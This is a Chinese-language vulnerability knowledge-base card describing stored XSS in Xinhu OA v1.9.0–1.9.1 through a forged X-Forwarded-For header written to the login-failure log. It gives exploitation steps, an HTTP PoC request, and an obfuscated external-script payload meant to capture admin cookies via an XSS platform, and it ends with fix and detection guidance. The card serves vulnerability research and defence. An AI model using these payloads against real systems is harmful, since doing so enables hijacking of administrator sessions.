---
id: web-generic-xss-xinhu-oa-xff-login-log-stored-xss
title: 信呼OA 登录失败日志信任 X-Forwarded-For：伪造 IP 写入 log 表，管理员查看“日志查看”页触发存储型 XSS 窃取后台会话
type: scenario
domain: web
path: web/generic/xss
technique: xinhu-oa-xff-login-failure-log-stored-xss
tags:
- php
- xinhu
- oa
- xss
- stored-xss
- x-forwarded-for
- log-injection
- admin-panel
cve: []
severity: high
confidence: high
affected_versions: 信呼OA v1.9.0 ~ v1.9.1
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1004
  verified_at: '2026-11-22T03:46:44+08:00'
  notes: 已对照原文核对：信呼 v1.9.0~1.9.1、loginMode.php addlogs 调用（原文笔误处截图实为 addlog 定义，卡内两种写法并存但链一致）、logModel.php 数组赋值与 mysql.php insert 模板、X-Forwarded-For 伪造 IP、变形 payload <sCRiPt/SrC=////xs.sb/Jwdu>、后台日志查看页弹框均与原文及截图一致；PoC 请求字段与图 06 Burp 抓包逐项一致。affected_versions 初稿已正确未改动。小差异：图 10 XSS 平台已收到含 Cookie 的回调记录，卡内说明写未展示最终窃取结果偏保守，不影响结论。
url: /docs/web/generic/xss/web-generic-xss-xinhu-oa-xff-login-log-stored-xss/
draft: false
kb_aliases:
- 信呼OA 存储型XSS
- 信呼 X-Forwarded-For XSS
- xinhu login log XSS
- addlogs IP XSS
- 后台日志存储型XSS
---

## 一句话结论

信呼OA v1.9.0~v1.9.1 在登录失败时会调用 `logClassModel::addlog('pc登录', ...)` 写操作日志，其中 `ip` 字段取自 `$this->rock->ip`（信任 `X-Forwarded-For`）。攻击者无需登录成功，只要提交一次带 `X-Forwarded-For: <script>...</script>` 的登录请求，恶意 IP 就被原样 INSERT 进日志表；管理员打开后台“日志查看”页面渲染 IP 列时脚本执行，可在管理员上下文中窃取 Cookie/发起后台操作。

## 原理

- **日志写入链**：`webmain/model/loginMode.php` 在登录校验失败分支调用 `addlogs('pc登录', '...', array('optid'=>..., 'optname'=>..., 'ip'=>$ip, 'web'=>..., 'device'=>...))`；`addlogs` 在 `logModel.php`（`logClassModel extends Model`）中对数组逐项赋值（`$arr['ip'] = $this->rock->ip`、`$arr['web'] = $this->rock->web`、`$arr['optdt'] = $this->rock->now()` 等），最后 `$this->insert($arr)` 进入 `include/class/mysql.php` 的 `insert()`，拼成 `INSERT INTO \`表\`(\`列\`) VALUES(...)` 执行。整条链路没有对 IP 数据做 HTML 编码或格式校验。
- **IP 为什么可控**：`$this->rock->ip` 的实现按 Web 惯例优先读取 `X-Forwarded-For`。攻击者在登录请求里加 `X-Forwarded-For: 127.0.0.1` 即可让后台日志显示伪造 IP；把它换成 HTML/JS 片段，同一字段就变成存储型 XSS payload。
- **为什么会执行**：后台“日志查看”（系统工具 → 日志查看）从 log 表读出记录，IP 等列由前端表格组件渲染，未做输出编码（DOM 中直接出现 `<script src="...">` 节点），浏览器按脚本解析。管理员每打开一次日志页、或翻页到该记录，脚本就执行一次。
- **未登录即可投递**：写日志发生在登录校验失败分支，攻击者不需要任何账号；只要目标登录页可达，就能持续注入记录。管理员查看日志是日常运维动作，触发概率高。
- **payload 为什么要变形**：直接把常见 `<script src=...></script>` 放进日志字段时，页面渲染后脚本没有按预期加载（DOM 显示 src 被拼坏/过滤器干扰），改用 `<sCRiPt/SrC=////xs.sb/Jwdu>`：用大小写混写绕过关键字匹配、用 `/` 代替标签名与属性间的空格、`////` 形成带多余斜杠的协议相对 URL（`//xs.sb/Jwdu`），使拼接后的 DOM 仍得到可加载的 `src`，从而成功执行 XSS 平台脚本。

## 触发条件

- 目标为信呼OA v1.9.0~v1.9.1（登录页可见 `Copyright ... 信呼协同办公系统v1.9.0`）。
- 登录接口可匿名访问，登录失败路径会写日志（默认行为）。
- 后台“日志查看”页面存在且管理员会查看；该页面渲染 IP 列时未做 HTML 转义。
- 管理员浏览器无严格 CSP、Cookie 非全部 HttpOnly（会话窃取依赖 Cookie 可读；即使 HttpOnly，也可用 XSS 发起同源后台操作）。

## 利用步骤

1. 访问 `/index.php?m=login`，用任意错误账号密码触发一次登录失败；抓包确认请求走 `index.php?a=check&m=login&d=&ajaxbool=true&md=...`。
2. 在请求头加入 `X-Forwarded-For: <script>alert(1)</script>` 重放；登录一次失败即写一条日志（可多次触发以囤积 payload 记录）。
3. 管理员打开后台“系统工具 → 日志查看”，IP 列渲染时弹框，证明存储型 XSS 成立。
4. 换用 XSS 平台/外带 payload，按页面拼接情况选择变形写法：`<sCRiPt/SrC=////your.xss.host/probe>`，确认日志页实际发出脚本请求后即可收集管理员 Cookie。
5. 拿到管理员会话后登录后台，或直接以管理员上下文调用后台功能（需自行评估授权范围）。

## PoC

```http
POST /index.php?a=check&m=login&d=&ajaxbool=true&md=982804 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
X-Forwarded-For: <script>alert(1)</script>

rempass=0&jmpass=false&device=1591549698583&ltype=0&adminuser=<base64>&adminpass=<base64>&yanzm=
```

日志页成功执行的变形 payload：

```html
<sCRiPt/SrC=////xs.sb/Jwdu>
```

说明：第一条请求中的 `adminuser`/`adminpass` 为登录表单字段（可任意错误值以触发失败日志）；XSS 平台地址替换为自有可访问地址。原文在本地环境实测后台弹框，Cookie 外带仅完成 payload 调试，未展示最终窃取结果。

## 变体与关联

- 同思路的其他产品：[[web-generic-xss-h3blog-username-xff-log-stored-xss]]（h3blog 的昵称/XFF 操作日志 XSS）。相同点是都信任 XFF 并写入后台日志；差异点是信呼案例走登录失败日志的 `logClassModel::addlog → insert` 链、后台为“日志查看”表格，且需要 `<sCRiPt/SrC=////...>` 变形才能在页面拼接中执行。
- 其他可写日志字段：`device`（User-Agent 派生）、`web`、`optname`、备注等，凡是日志表字段都可能在后台展示，均可尝试注入。
- 其他头：`X-Real-IP`、`Forwarded`、`Client-IP` 等若被同一 IP 获取逻辑信任，同样可写入。
- 关联信呼其他入口：[[web-generic-auth-xinhu-logincheck-empty-inheritance-bypass]]、[[web-generic-sqli-xinhu-getmfilv-fname-base64-insert]]（同系统的鉴权/SQL 注入问题）。

## 检测与防御

- **修复**：`$this->rock->ip` 不应直接信任 `X-Forwarded-For`，仅在可信代理后取值并按 IP 格式校验，非法值记 unknown；日志表字段在后台渲染时做 HTML 上下文编码（不要用 innerHTML 拼接）。
- **加固**：后台表格对 IP/操作人/备注列统一转义；Cookie 设置 HttpOnly/Secure/SameSite；后台页面部署 CSP 禁止内联脚本。
- **检测**：登录请求的 `X-Forwarded-For` 含 `<`、`>`、`script`、`onerror` 等 HTML 特征；log 表中出现非 IP 格式的 `ip` 字段；日志查看页加载外部脚本域名；管理员会话异常后台操作。
